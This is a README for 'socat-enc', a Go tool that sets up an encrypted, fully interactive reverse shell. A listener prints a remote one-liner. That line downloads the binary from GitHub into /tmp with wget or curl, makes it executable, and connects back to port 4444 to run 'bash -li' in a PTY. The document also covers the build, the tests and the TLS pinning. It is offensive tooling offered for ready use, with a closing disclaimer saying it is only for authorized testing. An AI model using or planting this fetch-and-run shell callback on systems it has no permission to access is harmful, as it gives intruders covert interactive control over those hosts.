# socat-enc: encrypted interactive TTY listener + connector

A single static Linux/amd64 binary that gives you the Method 2-style fully
interactive TTY from [ropnop's post](https://blog.ropnop.com/upgrading-simple-shells-to-fully-interactive-ttys/)
over TLS, with no plaintext shell traffic and no cert files to manage.

- **Listener:** run the binary on your machine. It creates an ephemeral TLS
  certificate and one-time token, prints a ready-to-paste remote one-liner,
  accepts one authenticated connection, and attaches the remote PTY to your
  local terminal.
- **Remote:** the generated one-liner downloads the same binary from this
  repository's GitHub release, verifies the listener's certificate fingerprint,
  authenticates with the one-time token, and launches `bash -li` in a PTY.

The published binary contains no secrets and is statically linked
(`CGO_ENABLED=0`). It needs only glibc-free Linux x86-64 and `bash` on the
remote side; no `socat`, OpenSSL CLI, CA files, or client keys are required.

## Quick start

On the listener machine:

```bash
curl -fsSL https://github.com/renz0kuken9/socat-enc/releases/latest/download/socat-enc-linux-amd64 -o socat-enc-linux-amd64
chmod +x socat-enc-linux-amd64

# Default mode is listen on 0.0.0.0:4444. Advertise an address the remote can reach:
./socat-enc-linux-amd64 --advertise 10.0.3.4
# or:
./socat-enc-linux-amd64 listen --bind 0.0.0.0 --port 4444 --advertise 10.0.3.4
```

The listener prints a line shaped like this (with fresh values each run):

```bash
(wget -qO /tmp/socat-enc 'https://github.com/renz0kuken9/socat-enc/releases/latest/download/socat-enc-linux-amd64' || curl -fsSL 'https://github.com/renz0kuken9/socat-enc/releases/latest/download/socat-enc-linux-amd64' -o /tmp/socat-enc) && chmod +x /tmp/socat-enc && /tmp/socat-enc connect '10.0.3.4:4444' --fingerprint <64-hex-sha256> --token <43-char-token>
```

Paste that one-liner into the remote shell. The listener then becomes a fully
interactive bash TTY: tab completion, history, job control, Ctrl-C, stderr,
and the initial terminal window size all work over TLS 1.3.

## How it works

1. The listener generates an ephemeral ECDSA P-256 server certificate and a
   256-bit random token on every run. It prints the certificate's SHA-256
   fingerprint and the token inside the remote one-liner.
2. The remote downloads the static binary from the latest GitHub release and
   connects with TLS 1.2+ (TLS 1.3 is negotiated by default).
3. The client verifies the exact SHA-256 pin of the listener's leaf
   certificate before sending the token. Any other certificate, including a
   valid one from a different CA, is rejected.
4. The client sends `AUTH1 <token>` inside TLS. The listener compares it in
   constant time and rejects invalid tokens, plaintext clients, and failed
   handshakes without attaching them to the terminal, then keeps waiting for
   the real client.
5. After authentication, the listener sends its terminal size, switches its
   local TTY to raw mode with echo off, and bridges TLS bytes to the terminal.
   The connector starts the configured shell (`bash -li` by default) in a new
   PTY with the advertised window size and stderr merged into the PTY.

The local terminal's `stty` state is restored when the session ends.

## Commands and flags

```text
socat-enc [listen] [flags]       Start the listener (default when no command is given)
socat-enc connect HOST:PORT --fingerprint HEX --token TOKEN [flags]
socat-enc version
socat-enc help
```

Listen flags:

- `--bind ADDR` — bind address (default `0.0.0.0`)
- `--port PORT` — listen port (default `4444`)
- `--advertise HOST` — hostname/IP placed in the generated one-liner; defaults
  to the bind address if non-wildcard, otherwise the first non-loopback IPv4
  address, falling back to `127.0.0.1`
- `--url URL` — override the binary download URL used in the one-liner

Connect flags:

- `--fingerprint HEX` — SHA-256 hex digest of the listener certificate
  (colons and uppercase hex are accepted)
- `--token TOKEN` — one-time token printed by the listener
- `--shell PATH` — shell to run in the remote PTY (default `bash`, invoked as
  `bash -li`)
- `--verbose` — print the negotiated TLS version/cipher and PTY size to stderr

Example local test:

```bash
# Terminal A:
./socat-enc-linux-amd64 --bind 127.0.0.1 --port 4444 --advertise 127.0.0.1
# Paste the printed connect command (or one-liner) in Terminal B.
```

## Build

Requires Go 1.26+ (older Go versions can be tried by lowering the `go` line
in `go.mod`, but the release was built with Go 1.26.6):

```bash
go mod download
CGO_ENABLED=0 GOOS=linux GOARCH=amd64 go build -trimpath \
  -ldflags '-s -w -X main.defaultBinaryURL=https://github.com/renz0kuken9/socat-enc/releases/latest/download/socat-enc-linux-amd64' \
  -o dist/socat-enc-linux-amd64 .
file dist/socat-enc-linux-amd64   # statically linked x86-64 ELF
```

## Tests

```bash
go vet ./...
python3 tests/test_binary.py
```

Latest run: **3/3 binary integration tests passed**. Tests write evidence to
`test-artifacts/binary-summary.json` (git-ignored). The generated GitHub
one-liner was also verified live against the published v1.0.0 release asset.

The tests run the real static binary and verify:

- The listener prints a correctly formed one-liner containing the URL,
  target address, certificate fingerprint, and token.
- Full interactivity through the encrypted binary: `[ -t 0 ]`, TERM fallback
  from `dumb` to `xterm-256color`, stderr merged into the PTY, 37x111 initial
  window-size propagation, tab completion, up-arrow history, Ctrl-C
  interrupting `sleep 60` without dropping the session, and background job
  control.
- A TCP relay inserted between connector and listener sees complete TLS
  records (handshake + ChangeCipherSpec + application_data) beginning with
  `16 03 01` / `16 03 03`. Negotiated: **TLS 1.3 /
  TLS_AES_128_GCM_SHA256**.
- Plaintext canaries appear in the local terminal transcript but **zero times**
  in the raw wire captures.
- Plaintext clients are rejected even if they send the correct token; clients
  with a wrong certificate pin, wrong token, or malformed arguments fail; the
  listener remains alive after failed probes and still accepts the real client.
- `version`, `help`, missing arguments, bad fingerprint input, and non-TTY
  listener startup behave correctly.

The earlier socat+cert-script implementation and its tests remain in
`scripts/` and `tests/test_encrypted_socat.py`.

## Security notes and limits

- **No secrets in the public binary or GitHub repo.** The certificate pin and
  token are generated per listener run and appear only in the printed
  one-liner. A new run invalidates the previous one-liner.
- **Protects shell traffic, not metadata.** Peer IPs, ports, timing, and packet
  sizes remain visible to a network observer. The token is visible to the
  remote host's process list/history because it is passed on the command line.
- **Token is a bearer credential for that session.** Anyone who obtains the
  one-liner before the legitimate client connects can race to use it; the
  listener accepts one authenticated connection and then exits.
- **TLS 1.2+ only**, with AEAD-only TLS 1.2 suites and exact leaf-certificate
  pinning. No plaintext/STARTTLS fallback exists.
- **Linux x86-64** static binary, tested on Debian Linux with bash 5.2. The
  remote side needs `wget` or `curl`, `chmod`, `/tmp` executable, and `bash`
(or `--shell` specifying another shell).
- Use only on systems you own or are explicitly authorized to test.
